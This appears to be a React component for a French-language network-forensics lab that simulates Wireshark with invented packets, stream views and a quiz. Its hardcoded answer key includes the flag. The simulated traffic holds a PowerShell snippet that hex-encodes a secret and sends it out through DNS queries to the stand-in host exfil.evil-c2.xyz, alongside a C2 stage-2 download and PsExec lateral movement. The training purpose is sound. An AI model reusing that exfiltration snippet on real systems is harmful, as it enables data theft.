import React, { useMemo, useState } from 'react';
import {
  CheckCircle2,
  Eye,
  FileSearch,
  Filter,
  Flag,
  Network,
  RotateCcw,
  Terminal,
  X,
} from 'lucide-react';
import { playClick, playError, playSuccess } from '../../utils/sound';

interface PcapWiresharkSimProps {
  onCompleteLab?: () => void;
}

interface PcapPacket {
  no: number;
  time: string;
  srcIp: string;
  srcPort: number;
  dstIp: string;
  dstPort: number;
  protocol: 'TCP' | 'HTTP' | 'DNS' | 'TLSv1.3' | 'SMB2';
  length: number;
  streamId: number;
  sni?: string;
  dnsQuery?: string;
  httpMethod?: string;
  info: string;
  layers: {
    ethernet: string;
    ip: string;
    transport: string;
    application: string[];
  };
  hexDump: string;
}

const PCAP_PACKETS: PcapPacket[] = [
  {
    no: 1,
    time: '0.000000',
    srcIp: '10.10.4.27',
    srcPort: 54102,
    dstIp: '10.10.1.10',
    dstPort: 53,
    protocol: 'DNS',
    length: 76,
    streamId: 0,
    dnsQuery: 'portal.cyberland.internal',
    info: 'Standard query 0x1a2b A portal.cyberland.internal',
    layers: {
      ethernet: 'Src: 00:50:56:a1:04:27 → Dst: 00:50:56:b0:01:10 (IPv4 0x0800)',
      ip: 'IPv4 Src: 10.10.4.27, Dst: 10.10.1.10, TTL: 128, Proto: UDP (17)',
      transport: 'UDP Src Port: 54102, Dst Port: 53, Length: 42',
      application: ['Transaction ID: 0x1a2b', 'Flags: 0x0100 Standard query', 'Query: portal.cyberland.internal (Type A, Class IN)'],
    },
    hexDump: '0000  1a 2b 01 00 00 01 00 00  00 00 00 00 06 70 6f 72  .+...........por\n0010  74 61 6c 09 63 79 62 65  72 6c 61 6e 64 08 69 6e  tal.cyberland.in',
  },
  {
    no: 2,
    time: '0.001420',
    srcIp: '10.10.1.10',
    srcPort: 53,
    dstIp: '10.10.4.27',
    dstPort: 54102,
    protocol: 'DNS',
    length: 92,
    streamId: 0,
    dnsQuery: 'portal.cyberland.internal',
    info: 'Standard query response 0x1a2b A 10.30.1.20',
    layers: {
      ethernet: 'Src: 00:50:56:b0:01:10 → Dst: 00:50:56:a1:04:27 (IPv4 0x0800)',
      ip: 'IPv4 Src: 10.10.1.10, Dst: 10.10.4.27, TTL: 64, Proto: UDP (17)',
      transport: 'UDP Src Port: 53, Dst Port: 54102, Length: 58',
      application: ['Transaction ID: 0x1a2b', 'Answer: portal.cyberland.internal → 10.30.1.20 (TTL 300)'],
    },
    hexDump: '0000  1a 2b 81 80 00 01 00 01  00 00 00 00 06 70 6f 72  .+...........por\n0010  c0 0c 00 01 00 01 00 00  01 2c 00 04 0a 1e 01 14  .........,......',
  },
  {
    no: 3,
    time: '1.142100',
    srcIp: '10.10.4.27',
    srcPort: 54118,
    dstIp: '198.51.100.77',
    dstPort: 443,
    protocol: 'TLSv1.3',
    length: 571,
    streamId: 1,
    sni: 'cdn-sync.evil-c2.xyz',
    info: 'Client Hello (SNI=cdn-sync.evil-c2.xyz, JA3=e7d705a3286e19ea42f587b344ee6865)',
    layers: {
      ethernet: 'Src: 00:50:56:a1:04:27 → Dst: 00:50:56:ff:00:01 (Gateway)',
      ip: 'IPv4 Src: 10.10.4.27, Dst: 198.51.100.77, TTL: 128, Proto: TCP (6)',
      transport: 'TCP Src Port: 54118, Dst Port: 443, Seq: 1, Ack: 1, Flags: [PSH, ACK]',
      application: [
        'TLSv1.3 Handshake Protocol: Client Hello',
        'Extension server_name (SNI): cdn-sync.evil-c2.xyz',
        'JA3 Fingerprint: e7d705a3286e19ea42f587b344ee6865 (Cobalt Strike Profile)',
      ],
    },
    hexDump: '0000  16 03 01 02 00 01 00 01  fc 03 03 a8 19 42 7e c1  .............B~.\n0010  63 64 6e 2d 73 79 6e 63  2e 65 76 69 6c 2d 63 32  cdn-sync.evil-c2',
  },
  {
    no: 4,
    time: '1.189500',
    srcIp: '198.51.100.77',
    srcPort: 443,
    dstIp: '10.10.4.27',
    dstPort: 54118,
    protocol: 'TLSv1.3',
    length: 1440,
    streamId: 1,
    sni: 'cdn-sync.evil-c2.xyz',
    info: 'Server Hello, Change Cipher Spec, Application Data (Self-signed CN=*.evil-c2.xyz)',
    layers: {
      ethernet: 'Src: 00:50:56:ff:00:01 → Dst: 00:50:56:a1:04:27',
      ip: 'IPv4 Src: 198.51.100.77, Dst: 10.10.4.27, TTL: 51, Proto: TCP (6)',
      transport: 'TCP Src Port: 443, Dst Port: 54118, Seq: 1, Ack: 518',
      application: ['TLSv1.3 Server Hello', 'Cipher Suite: TLS_AES_256_GCM_SHA384', 'Certificate Subject: CN=*.evil-c2.xyz (Self-signed)'],
    },
    hexDump: '0000  16 03 03 00 7a 02 00 00  76 03 03 91 2f 00 e4 8b  ....z...v.../...\n0010  17 03 03 04 92 e1 09 73  aa 55 4c 12 9d 40 31 c9  .......s.UL..@1.',
  },
  {
    no: 5,
    time: '2.405000',
    srcIp: '10.10.4.27',
    srcPort: 54129,
    dstIp: '198.51.100.77',
    dstPort: 8080,
    protocol: 'TCP',
    length: 66,
    streamId: 2,
    info: '54129 → 8080 [SYN] Seq=0 Win=64240 Len=0 MSS=1460',
    layers: {
      ethernet: 'Src: 00:50:56:a1:04:27 → Dst: 00:50:56:ff:00:01',
      ip: 'IPv4 Src: 10.10.4.27, Dst: 198.51.100.77, TTL: 128, Proto: TCP (6)',
      transport: 'TCP Src Port: 54129, Dst Port: 8080, Flags: [SYN]',
      application: ['TCP 3-way handshake initiation towards C2 staging port 8080'],
    },
    hexDump: '0000  d3 71 1f 90 12 34 56 78  00 00 00 00 80 02 fa f0  .q...4Vx........',
  },
  {
    no: 6,
    time: '2.432110',
    srcIp: '10.10.4.27',
    srcPort: 54129,
    dstIp: '198.51.100.77',
    dstPort: 8080,
    protocol: 'HTTP',
    length: 284,
    streamId: 2,
    httpMethod: 'GET',
    info: 'GET /api/v1/stage2.ps1?host=WKS-07 HTTP/1.1',
    layers: {
      ethernet: 'Src: 00:50:56:a1:04:27 → Dst: 00:50:56:ff:00:01',
      ip: 'IPv4 Src: 10.10.4.27, Dst: 198.51.100.77, TTL: 128, Proto: TCP (6)',
      transport: 'TCP Src Port: 54129, Dst Port: 8080, Seq: 1, Ack: 1, Flags: [PSH, ACK]',
      application: [
        'GET /api/v1/stage2.ps1?host=WKS-07 HTTP/1.1',
        'Host: 198.51.100.77:8080',
        'User-Agent: Mozilla/5.0 (WindowsPowerShell/5.1)',
        'X-Beacon-ID: WKS07-9941',
      ],
    },
    hexDump: '0000  47 45 54 20 2f 61 70 69  2f 76 31 2f 73 74 61 67  GET /api/v1/stag\n0010  65 32 2e 70 73 31 3f 68  6f 73 74 3d 57 4b 53 2d  e2.ps1?host=WKS-',
  },
  {
    no: 7,
    time: '2.468900',
    srcIp: '198.51.100.77',
    srcPort: 8080,
    dstIp: '10.10.4.27',
    dstPort: 54129,
    protocol: 'HTTP',
    length: 512,
    streamId: 2,
    info: 'HTTP/1.1 200 OK (text/plain · PowerShell C2 stage2 + FLAG)',
    layers: {
      ethernet: 'Src: 00:50:56:ff:00:01 → Dst: 00:50:56:a1:04:27',
      ip: 'IPv4 Src: 198.51.100.77, Dst: 10.10.4.27, TTL: 51, Proto: TCP (6)',
      transport: 'TCP Src Port: 8080, Dst Port: 54129, Seq: 1, Ack: 219, Flags: [PSH, ACK]',
      application: [
        'HTTP/1.1 200 OK',
        'Content-Type: text/plain',
        'Payload: $b="FLAG{PCAP_DNS_EXFIL_42}"; nslookup "$b.exfil.evil-c2.xyz"',
      ],
    },
    hexDump: '0000  48 54 54 50 2f 31 2e 31  20 32 30 30 20 4f 4b 0d  HTTP/1.1 200 OK.\n0010  46 4c 41 47 7b 50 43 41  50 5f 44 4e 53 5f 45 58  FLAG{PCAP_DNS_EX',
  },
  {
    no: 8,
    time: '3.101220',
    srcIp: '10.10.4.27',
    srcPort: 58901,
    dstIp: '10.10.1.10',
    dstPort: 53,
    protocol: 'DNS',
    length: 124,
    streamId: 3,
    dnsQuery: '464c41477b50434150.exfil.evil-c2.xyz',
    info: 'Standard query 0x8f11 TXT 464c41477b50434150.exfil.evil-c2.xyz (DNS Tunneling!)',
    layers: {
      ethernet: 'Src: 00:50:56:a1:04:27 → Dst: 00:50:56:b0:01:10',
      ip: 'IPv4 Src: 10.10.4.27, Dst: 10.10.1.10, TTL: 128, Proto: UDP (17)',
      transport: 'UDP Src Port: 58901, Dst Port: 53, Length: 90',
      application: [
        'Query Type: TXT (16)',
        'Subdomain Hex-Encoded: 464c41477b50434150 ("FLAG{PCAP")',
        'Target Exfiltration Zone: exfil.evil-c2.xyz',
      ],
    },
    hexDump: '0000  8f 11 01 00 00 01 00 00  00 00 00 00 12 34 36 34  .............464\n0010  63 34 31 34 37 05 65 78  66 69 6c 07 65 76 69 6c  c4147.exfil.evil',
  },
  {
    no: 9,
    time: '3.604100',
    srcIp: '10.10.4.27',
    srcPort: 58902,
    dstIp: '10.10.1.10',
    dstPort: 53,
    protocol: 'DNS',
    length: 128,
    streamId: 3,
    dnsQuery: '5f444e535f455846494c.exfil.evil-c2.xyz',
    info: 'Standard query 0x8f12 TXT 5f444e535f455846494c.exfil.evil-c2.xyz (Chunk 2/2)',
    layers: {
      ethernet: 'Src: 00:50:56:a1:04:27 → Dst: 00:50:56:b0:01:10',
      ip: 'IPv4 Src: 10.10.4.27, Dst: 10.10.1.10, TTL: 128, Proto: UDP (17)',
      transport: 'UDP Src Port: 58902, Dst Port: 53, Length: 94',
      application: [
        'Query Type: TXT (16)',
        'Subdomain Hex-Encoded: 5f444e535f455846494c ("_DNS_EXFIL")',
        'Target Exfiltration Zone: exfil.evil-c2.xyz',
      ],
    },
    hexDump: '0000  8f 12 01 00 00 01 00 00  00 00 00 00 14 35 66 34  .............5f4\n0010  34 34 65 35 33 05 65 78  66 69 6c 07 65 76 69 6c  44e53.exfil.evil',
  },
  {
    no: 10,
    time: '5.214800',
    srcIp: '10.10.4.27',
    srcPort: 54199,
    dstIp: '10.30.1.50',
    dstPort: 445,
    protocol: 'SMB2',
    length: 194,
    streamId: 4,
    info: 'Tree Connect Request Tree: \\\\10.30.1.50\\ADMIN$ (Mouvement latéral PsExec)',
    layers: {
      ethernet: 'Src: 00:50:56:a1:04:27 → Dst: 00:50:56:c0:01:50',
      ip: 'IPv4 Src: 10.10.4.27, Dst: 10.30.1.50, TTL: 128, Proto: TCP (6)',
      transport: 'TCP Src Port: 54199, Dst Port: 445, Flags: [PSH, ACK]',
      application: [
        'SMB2 (Server Message Block Protocol version 2)',
        'Command: Tree Connect (3)',
        'Path: \\\\10.30.1.50\\ADMIN$ (Accès partage administratif distant)',
      ],
    },
    hexDump: '0000  fe 53 4d 42 40 00 00 00  00 00 00 00 03 00 01 00  .SMB@...........\n0010  5c 5c 31 30 2e 33 30 2e  31 2e 35 30 5c 41 44 4d  \\\\10.30.1.50\\ADM',
  },
  {
    no: 11,
    time: '5.280100',
    srcIp: '10.10.4.27',
    srcPort: 54199,
    dstIp: '10.30.1.50',
    dstPort: 445,
    protocol: 'SMB2',
    length: 238,
    streamId: 4,
    info: 'Create Request File: PSEXESVC.exe (Exécution distante sur SRV-FILES-01)',
    layers: {
      ethernet: 'Src: 00:50:56:a1:04:27 → Dst: 00:50:56:c0:01:50',
      ip: 'IPv4 Src: 10.10.4.27, Dst: 10.30.1.50, TTL: 128, Proto: TCP (6)',
      transport: 'TCP Src Port: 54199, Dst Port: 445, Flags: [PSH, ACK]',
      application: [
        'SMB2 Create Request (5)',
        'Filename: PSEXESVC.exe',
        'Desired Access: Generic Write (Upload binaire mouvement latéral)',
      ],
    },
    hexDump: '0000  fe 53 4d 42 40 00 00 00  00 00 00 00 05 00 01 00  .SMB@...........\n0010  50 53 45 58 45 53 56 43  2e 65 78 65 00 00 00 00  PSEXESVC.exe....',
  },
];

const STREAM_TRANSCRIPTS: Record<number, { title: string; lines: { dir: 'client' | 'server'; text: string }[] }> = {
  1: {
    title: 'Follow TCP Stream #1 · TLSv1.3 (10.10.4.27:54118 ↔ 198.51.100.77:443)',
    lines: [
      { dir: 'client', text: '[TLS ClientHello] SNI: cdn-sync.evil-c2.xyz | JA3: e7d705a3286e19ea42f587b344ee6865' },
      { dir: 'server', text: '[TLS ServerHello] Cert CN=*.evil-c2.xyz (Self-Signed) | TLS_AES_256_GCM_SHA384' },
      { dir: 'client', text: '[Encrypted Application Data — 312 bytes · Beacon interval 60s]' },
    ],
  },
  2: {
    title: 'Follow TCP Stream #2 · HTTP C2 Staging (10.10.4.27:54129 ↔ 198.51.100.77:8080)',
    lines: [
      {
        dir: 'client',
        text: 'GET /api/v1/stage2.ps1?host=WKS-07 HTTP/1.1\nHost: 198.51.100.77:8080\nUser-Agent: Mozilla/5.0 (WindowsPowerShell/5.1)\nX-Beacon-ID: WKS07-9941',
      },
      {
        dir: 'server',
        text: 'HTTP/1.1 200 OK\nContent-Type: text/plain\n\n# Stage 2 Exfiltration Payload\n$token = "FLAG{PCAP_DNS_EXFIL_42}"\n$hex = ([System.Text.Encoding]::UTF8.GetBytes($token) | ForEach-Object { $_.ToString("x2") }) -join ""\nResolve-DnsName -Type TXT "$hex.exfil.evil-c2.xyz"',
      },
    ],
  },
  3: {
    title: 'Follow UDP Stream #3 · DNS Tunneling (10.10.4.27 → 10.10.1.10:53)',
    lines: [
      { dir: 'client', text: 'QUERY TXT 464c41477b50434150.exfil.evil-c2.xyz  (Hex decode: "FLAG{PCAP")' },
      { dir: 'client', text: 'QUERY TXT 5f444e535f455846494c.exfil.evil-c2.xyz (Hex decode: "_DNS_EXFIL")' },
    ],
  },
  4: {
    title: 'Follow TCP Stream #4 · SMB2 Lateral Movement (10.10.4.27 → 10.30.1.50:445)',
    lines: [
      { dir: 'client', text: 'SMB2 Tree Connect Request: \\\\10.30.1.50\\ADMIN$' },
      { dir: 'server', text: 'SMB2 Tree Connect Response: STATUS_SUCCESS' },
      { dir: 'client', text: 'SMB2 Create Request: PSEXESVC.exe (Upload vers C:\\Windows\\PSEXESVC.exe)' },
    ],
  },
};

interface PcapQuestion {
  id: string;
  prompt: string;
  placeholder: string;
  accepted: string[];
  hint: string;
}

const PCAP_QUESTIONS: PcapQuestion[] = [
  {
    id: 'q_c2_ip',
    prompt: '1. Quelle est l’adresse IP publique du serveur C2 contacté en TLS (SNI) et HTTP:8080 ?',
    placeholder: 'Ex : 198.51.100.77',
    accepted: ['198.51.100.77'],
    hint: 'Filtrez par `tls` ou `http` et lisez la colonne Destination.',
  },
  {
    id: 'q_dns_zone',
    prompt: '2. Quel domaine racine d’exfiltration est utilisé pour le DNS Tunneling (requêtes TXT) ?',
    placeholder: 'Ex : exfil.evil-c2.xyz',
    accepted: ['exfil.evil-c2.xyz', 'evil-c2.xyz'],
    hint: 'Tapez le filtre `dns` et observez les paquets #8 et #9.',
  },
  {
    id: 'q_flag',
    prompt: '3. Utilisez « Follow TCP Stream » sur le flux HTTP (#6/#7) pour extraire le FLAG{...} :',
    placeholder: 'FLAG{...}',
    accepted: ['FLAG{PCAP_DNS_EXFIL_42}'],
    hint: 'Cliquez sur le paquet #6 ou #7 puis sur le bouton « Follow TCP Stream ».',
  },
  {
    id: 'q_smb_share',
    prompt: '4. Quel partage administratif SMB2 est ciblé lors du mouvement latéral vers 10.30.1.50 ?',
    placeholder: 'Ex : ADMIN$',
    accepted: ['ADMIN$', '\\\\10.30.1.50\\ADMIN$'],
    hint: 'Filtrez par `smb2` et inspectez le paquet #10.',
  },
];

function matchesWiresharkFilter(pkt: PcapPacket, rawFilter: string): boolean {
  const f = rawFilter.trim().toLowerCase();
  if (!f) return true;
  if (f === 'dns' || f === 'dns.qry.name') return pkt.protocol === 'DNS';
  if (f === 'http') return pkt.protocol === 'HTTP';
  if (f === 'http.request') return pkt.protocol === 'HTTP' && Boolean(pkt.httpMethod);
  if (f === 'tls' || f === 'tls.handshake.sni') return pkt.protocol === 'TLSv1.3';
  if (f === 'smb2' || f === 'smb') return pkt.protocol === 'SMB2';
  if (f === 'tcp') return pkt.protocol !== 'DNS';

  const streamMatch = f.match(/^tcp\.stream\s*(?:eq|==)\s*(\d+)$/);
  if (streamMatch) {
    return pkt.streamId === Number(streamMatch[1]);
  }
  const ipMatch = f.match(/^ip\.addr\s*==\s*([0-9.]+)$/);
  if (ipMatch) {
    return pkt.srcIp === ipMatch[1] || pkt.dstIp === ipMatch[1];
  }
  return (
    pkt.protocol.toLowerCase().includes(f) ||
    pkt.srcIp.includes(f) ||
    pkt.dstIp.includes(f) ||
    pkt.info.toLowerCase().includes(f) ||
    (pkt.sni?.toLowerCase().includes(f) ?? false) ||
    (pkt.dnsQuery?.toLowerCase().includes(f) ?? false)
  );
}

export const PcapWiresharkSim: React.FC<PcapWiresharkSimProps> = ({ onCompleteLab }) => {
  const [filterInput, setFilterInput] = useState<string>('');
  const [selectedPacketNo, setSelectedPacketNo] = useState<number>(6);
  const [streamModalId, setStreamModalId] = useState<number | null>(null);
  const [answers, setAnswers] = useState<Record<string, string>>({});
  const [solvedIds, setSolvedIds] = useState<string[]>([]);
  const [hintShown, setHintShown] = useState<Record<string, boolean>>({});
  const [errorId, setErrorId] = useState<string | null>(null);
  const [awarded, setAwarded] = useState(false);

  const visiblePackets = useMemo(
    () => PCAP_PACKETS.filter((p) => matchesWiresharkFilter(p, filterInput)),
    [filterInput]
  );

  const selectedPacket = useMemo(
    () =>
      visiblePackets.find((p) => p.no === selectedPacketNo) ??
      visiblePackets[0] ??
      PCAP_PACKETS[0],
    [visiblePackets, selectedPacketNo]
  );

  const handleCheckAnswer = (q: PcapQuestion, e: React.FormEvent) => {
    e.preventDefault();
    const val = (answers[q.id] ?? '').trim().toLowerCase();
    const ok = q.accepted.some((a) => a.toLowerCase() === val);
    if (ok) {
      playSuccess();
      setErrorId(null);
      if (!solvedIds.includes(q.id)) {
        const next = [...solvedIds, q.id];
        setSolvedIds(next);
        if (next.length === PCAP_QUESTIONS.length && !awarded) {
          setAwarded(true);
          onCompleteLab?.();
        }
      }
    } else {
      playError();
      setErrorId(q.id);
    }
  };

  return (
    <div className="space-y-6">
      {/* Header */}
      <div className="rounded-2xl border border-slate-200 dark:border-white/[0.10] bg-white dark:bg-[#0D1424] p-5 sm:p-6 flex flex-col lg:flex-row lg:items-center lg:justify-between gap-4">
        <div className="space-y-1">
          <p className="text-xs font-mono font-semibold text-action-deep dark:text-action">
            Forensic Réseau · Capture incident_corp_2026.pcapng
          </p>
          <h2 className="font-display text-xl sm:text-2xl font-bold text-slate-900 dark:text-white flex items-center gap-2">
            <Network className="w-5 h-5 text-action-deep dark:text-action" />
            Inspecteur PCAP / Wireshark interactif
          </h2>
          <p className="text-sm text-slate-600 dark:text-slate-400">
            Appliquez des filtres Wireshark, inspectez les en-têtes protocolaires, reconstruisez les flux TCP et extrayez le flag d’exfiltration.
          </p>
        </div>

        <div className="flex items-center gap-4 shrink-0">
          <div>
            <div className="text-xs font-mono text-slate-600 dark:text-slate-400">Enquête PCAP</div>
            <div className="text-lg font-bold font-mono tabular-nums text-amber-700 dark:text-reward">
              {solvedIds.length} / {PCAP_QUESTIONS.length} preuves
            </div>
          </div>
          <button
            type="button"
            onClick={() => {
              playClick();
              setFilterInput('');
              setSelectedPacketNo(6);
              setStreamModalId(null);
            }}
            className="inline-flex items-center gap-1.5 px-3 py-2 text-xs font-semibold rounded-lg border border-slate-200 dark:border-slate-700 text-slate-700 dark:text-slate-300 hover:bg-slate-50 dark:hover:bg-slate-800 transition-colors"
          >
            <RotateCcw className="w-3.5 h-3.5" />
            Effacer filtre
          </button>
        </div>
      </div>

      {/* Wireshark Display Filter Bar */}
      <div className="rounded-2xl border border-slate-200 dark:border-white/[0.10] bg-white dark:bg-[#0D1424] p-4 space-y-3">
        <div className="flex flex-col sm:flex-row gap-2">
          <div className="relative flex-1">
            <Filter className="w-4 h-4 text-slate-400 absolute left-3 top-1/2 -translate-y-1/2" />
            <input
              type="text"
              value={filterInput}
              aria-label="Filtre d’affichage Wireshark"
              onChange={(e) => setFilterInput(e.target.value)}
              placeholder="Filtre d’affichage Wireshark (ex: dns, http.request, tls.handshake.sni, tcp.stream eq 2, smb2, ip.addr == 198.51.100.77)"
              className="w-full pl-9 pr-3 py-2 text-xs font-mono rounded-lg border border-slate-300 dark:border-slate-700 bg-slate-50 dark:bg-slate-900 text-slate-900 dark:text-emerald-300 focus:outline-none focus:ring-2 focus:ring-teal-500"
            />
          </div>
          <button
            type="button"
            onClick={() => {
              playClick();
              setStreamModalId(selectedPacket.streamId);
            }}
            disabled={!STREAM_TRANSCRIPTS[selectedPacket.streamId]}
            className="inline-flex items-center justify-center gap-1.5 px-4 py-2 text-xs font-semibold text-white bg-action-deep hover:bg-teal-800 disabled:opacity-40 rounded-lg transition-colors whitespace-nowrap"
          >
            <Eye className="w-3.5 h-3.5" />
            Follow TCP/UDP Stream #{selectedPacket.streamId}
          </button>
        </div>

        <div className="flex flex-wrap items-center gap-1.5">
          <span className="text-xs font-mono text-slate-600 dark:text-slate-400 mr-1">Filtres rapides :</span>
          {['', 'dns', 'http.request', 'tls.handshake.sni', 'tcp.stream eq 2', 'smb2', 'ip.addr == 198.51.100.77'].map(
            (preset) => (
              <button
                key={preset || 'all'}
                type="button"
                onClick={() => {
                  playClick();
                  setFilterInput(preset);
                }}
                className={`px-2.5 py-1 text-xs font-mono font-semibold rounded-md transition-colors ${
                  filterInput === preset
                    ? 'bg-action-deep text-white'
                    : 'bg-slate-100 dark:bg-slate-800 text-slate-700 dark:text-slate-300 hover:bg-teal-100 dark:hover:bg-teal-900/40'
                }`}
              >
                {preset || 'Tous (11)'}
              </button>
            )
          )}
        </div>
      </div>

      {/* Pane 1: Packet List Table */}
      <div className="rounded-2xl border border-slate-200 dark:border-white/[0.10] bg-white dark:bg-[#0D1424] overflow-hidden">
        <div tabIndex={0} className="overflow-x-auto">
          <table className="w-full text-left border-collapse text-xs font-mono">
            <thead>
              <tr className="bg-slate-100 dark:bg-slate-900 border-b border-slate-200 dark:border-white/[0.08] text-slate-600 dark:text-slate-400">
                <th className="py-2.5 px-3">No.</th>
                <th className="py-2.5 px-3">Time</th>
                <th className="py-2.5 px-3">Source</th>
                <th className="py-2.5 px-3">Destination</th>
                <th className="py-2.5 px-3">Proto</th>
                <th className="py-2.5 px-3">Len</th>
                <th className="py-2.5 px-3">Info</th>
              </tr>
            </thead>
            <tbody className="divide-y divide-slate-200/70 dark:divide-white/[0.06]">
              {visiblePackets.map((pkt) => {
                const selected = pkt.no === selectedPacket.no;
                const protoColor =
                  pkt.protocol === 'DNS'
                    ? 'text-sky-700 dark:text-sky-300'
                    : pkt.protocol === 'HTTP'
                      ? 'text-emerald-700 dark:text-emerald-300'
                      : pkt.protocol === 'TLSv1.3'
                        ? 'text-violet-700 dark:text-violet-300'
                        : pkt.protocol === 'SMB2'
                          ? 'text-amber-700 dark:text-amber-300'
                          : 'text-slate-700 dark:text-slate-300';
                return (
                  <tr
                    key={pkt.no}
                    tabIndex={0}
                    aria-current={selected}
                    onKeyDown={(e) => {
                      if (e.key === 'Enter' && e.target === e.currentTarget) e.currentTarget.click();
                    }}
                    onClick={() => {
                      playClick();
                      setSelectedPacketNo(pkt.no);
                    }}
                    className={`cursor-pointer transition-colors ${
                      selected
                        ? 'bg-teal-100/80 dark:bg-teal-500/20'
                        : 'hover:bg-slate-50 dark:hover:bg-slate-800/40'
                    }`}
                  >
                    <td className="py-2 px-3 tabular-nums font-bold">{pkt.no}</td>
                    <td className="py-2 px-3 tabular-nums text-slate-600 dark:text-slate-400">{pkt.time}</td>
                    <td className="py-2 px-3">{pkt.srcIp}</td>
                    <td className="py-2 px-3">{pkt.dstIp}</td>
                    <td className={`py-2 px-3 font-bold ${protoColor}`}>{pkt.protocol}</td>
                    <td className="py-2 px-3 tabular-nums text-slate-600 dark:text-slate-400">{pkt.length}</td>
                    <td className="py-2 px-3 text-slate-800 dark:text-slate-200">{pkt.info}</td>
                  </tr>
                );
              })}
              {visiblePackets.length === 0 && (
                <tr>
                  <td colSpan={7} className="py-6 text-center text-slate-600 dark:text-slate-400">
                    Aucun paquet ne correspond au filtre « {filterInput} ».
                  </td>
                </tr>
              )}
            </tbody>
          </table>
        </div>
      </div>

      {/* Pane 2 & 3: Packet Details Tree + Hex Dump */}
      <div className="grid grid-cols-1 lg:grid-cols-12 gap-6">
        <section className="lg:col-span-7 rounded-2xl border border-slate-200 dark:border-white/[0.10] bg-white dark:bg-[#0D1424] p-5 space-y-3">
          <h3 className="text-sm font-bold text-slate-900 dark:text-white flex items-center gap-2">
            <FileSearch className="w-4 h-4 text-action-deep dark:text-action" />
            Dissection du Paquet #{selectedPacket.no} ({selectedPacket.protocol})
          </h3>
          <div className="space-y-2 text-xs font-mono">
            <div className="p-2.5 rounded-lg bg-slate-50 dark:bg-slate-900 text-slate-700 dark:text-slate-300">
              <span className="font-bold text-slate-900 dark:text-white">▸ Ethernet II :</span>{' '}
              {selectedPacket.layers.ethernet}
            </div>
            <div className="p-2.5 rounded-lg bg-slate-50 dark:bg-slate-900 text-slate-700 dark:text-slate-300">
              <span className="font-bold text-slate-900 dark:text-white">▸ Internet Protocol v4 :</span>{' '}
              {selectedPacket.layers.ip}
            </div>
            <div className="p-2.5 rounded-lg bg-slate-50 dark:bg-slate-900 text-slate-700 dark:text-slate-300">
              <span className="font-bold text-slate-900 dark:text-white">▸ Transport :</span>{' '}
              {selectedPacket.layers.transport}
            </div>
            <div className="p-3 rounded-lg bg-teal-50/70 dark:bg-teal-950/30 border border-teal-200/70 dark:border-teal-800/60 space-y-1">
              <div className="font-bold text-action-deep dark:text-action">
                ▾ Couche Application ({selectedPacket.protocol})
              </div>
              {selectedPacket.layers.application.map((line, i) => (
                <div key={i} className="text-slate-800 dark:text-teal-100 pl-3">
                  {line}
                </div>
              ))}
            </div>
          </div>
        </section>

        <section className="lg:col-span-5 rounded-2xl border border-slate-200 dark:border-white/[0.10] bg-slate-950 p-5 space-y-3">
          <div className="text-xs font-mono font-bold text-slate-300 flex items-center gap-2">
            <Terminal className="w-4 h-4 text-action" />
            Hex / ASCII Payload Dump (Paquet #{selectedPacket.no})
          </div>
          <pre tabIndex={0} className="text-xs font-mono text-emerald-300 overflow-x-auto leading-relaxed">
            {selectedPacket.hexDump}
          </pre>
        </section>
      </div>

      {/* Follow TCP/UDP Stream Viewer */}
      {streamModalId !== null && STREAM_TRANSCRIPTS[streamModalId] && (
        <section className="rounded-2xl border-2 border-action-deep bg-slate-950 p-5 space-y-4">
          <div className="flex items-center justify-between gap-3">
            <div className="text-xs font-mono font-bold text-action">
              {STREAM_TRANSCRIPTS[streamModalId].title}
            </div>
            <button
              type="button"
              onClick={() => {
                playClick();
                setStreamModalId(null);
              }}
              className="text-slate-400 hover:text-white p-1 rounded-md"
              aria-label="Fermer la vue Follow Stream"
            >
              <X className="w-4 h-4" />
            </button>
          </div>
          <div className="space-y-3">
            {STREAM_TRANSCRIPTS[streamModalId].lines.map((entry, idx) => (
              <pre
                key={idx}
                className={`p-3 rounded-lg text-xs font-mono overflow-x-auto whitespace-pre-wrap ${
                  entry.dir === 'client'
                    ? 'bg-rose-950/50 text-rose-200 border border-rose-500/30'
                    : 'bg-teal-950/50 text-teal-200 border border-teal-500/30'
                }`}
              >
                {entry.dir === 'client' ? '[CLIENT → SERVER]\n' : '[SERVER → CLIENT]\n'}
                {entry.text}
              </pre>
            ))}
          </div>
        </section>
      )}

      {/* Forensic Questions & Flag Validation */}
      <section className="rounded-2xl border border-slate-200 dark:border-white/[0.10] bg-white dark:bg-[#0D1424] p-5 space-y-4">
        <div className="flex items-center justify-between gap-2">
          <h3 className="text-sm font-bold text-slate-900 dark:text-white flex items-center gap-2">
            <Flag className="w-4 h-4 text-action-deep dark:text-action" />
            Questions d’investigation PCAP (Validez les 4 preuves pour +140 XP)
          </h3>
          <span className="text-xs font-mono text-slate-600 dark:text-slate-400">
            {solvedIds.length}/{PCAP_QUESTIONS.length} validées
          </span>
        </div>

        <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
          {PCAP_QUESTIONS.map((q) => {
            const solved = solvedIds.includes(q.id);
            return (
              <form
                key={q.id}
                onSubmit={(e) => handleCheckAnswer(q, e)}
                className={`p-4 rounded-xl border space-y-2.5 ${
                  solved
                    ? 'border-amber-300 dark:border-reward/40 bg-amber-50/60 dark:bg-reward/10'
                    : 'border-slate-200 dark:border-white/[0.08] bg-slate-50/60 dark:bg-slate-900/50'
                }`}
              >
                <div className="text-xs font-semibold text-slate-900 dark:text-white leading-snug">
                  {q.prompt}
                </div>
                {solved ? (
                  <div className="text-xs font-mono font-bold text-amber-700 dark:text-reward flex items-center gap-1.5">
                    <CheckCircle2 className="w-4 h-4" />
                    Preuve validée ({q.accepted[0]})
                  </div>
                ) : (
                  <>
                    <div className="flex gap-2">
                      <input
                        type="text"
                        value={answers[q.id] ?? ''}
                        onChange={(e) => setAnswers((prev) => ({ ...prev, [q.id]: e.target.value }))}
                        placeholder={q.placeholder}
                        aria-label={q.prompt}
                        className="flex-1 px-3 py-1.5 text-xs font-mono rounded-lg border border-slate-300 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-white focus:outline-none focus:ring-2 focus:ring-teal-500"
                      />
                      <button
                        type="submit"
                        className="px-3 py-1.5 text-xs font-semibold text-white bg-action-deep hover:bg-teal-800 rounded-lg transition-colors whitespace-nowrap"
                      >
                        Valider
                      </button>
                    </div>
                    <div className="flex items-center justify-between text-xs">
                      <button
                        type="button"
                        onClick={() => {
                          playClick();
                          setHintShown((prev) => ({ ...prev, [q.id]: !prev[q.id] }));
                        }}
                        className="text-action-deep dark:text-action hover:underline font-medium"
                      >
                        {hintShown[q.id] ? 'Masquer l’indice' : 'Voir un indice'}
